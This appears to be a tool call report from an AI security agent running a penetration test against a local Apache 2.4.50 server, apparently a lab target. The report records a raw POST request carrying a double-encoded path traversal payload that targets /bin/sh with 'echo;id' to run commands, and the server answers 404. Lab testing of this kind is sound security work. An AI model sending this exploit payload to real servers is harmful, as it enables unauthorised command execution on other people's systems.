# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-1
- **Call ID**: 3ETZ3UNKJFCifjrhnnAAZjtsrI4

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: "no"
keyword: uid
method: POST
packet: |-
    POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/bin/sh HTTP/1.1
    Host: 127.0.0.1:32835
    Content-Type: application/x-www-form-urlencoded
    Connection: close

    echo;id
redirect-times: 0
show-request: "yes"
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: Packet (raw HTTP request)
[info] packet target: [POST] http://127.0.0.1:32835/cgi-bin/.%25%2532%2565/.%25%2532%2565/.%25%2532%2565/bin/sh (https=false)
[info] request packet (177 bytes):
POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/bin/sh HTTP/1.1
Host: 127.0.0.1:32835
Content-Type: application/x-www-form-urlencoded
Connection: close
Content-Length: 7

echo;id
[info] remote 127.0.0.1:32835 is open
[info] dns: 217ns, connect: 415.144µs, server: 441.084µs, total: 1.724987ms
[info] response: HTTP/1.1 404 Not Found (body size: 196)
[info] request packet [size:177] saved to /home/djx/yakit-projects/temp/http-request-4241418674.txt
[info] response packet [size:374] saved to /home/djx/yakit-projects/temp/http-response-3187341249.txt
[info] response packet (374 bytes):
HTTP/1.1 404 Not Found
Date: Sun, 31 May 2026 05:12:00 GMT
Server: Apache/2.4.50 (Unix)
Connection: close
Content-Type: text/html; charset=iso-8859-1
Content-Length: 196

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">
<html><head>
<title>404 Not Found</title>
</head><body>
<h1>Not Found</h1>
<p>The requested URL was not found on this server.</p>
</body></html>

[info] searching keyword pattern: uid
``````````

## STDERR

(empty)
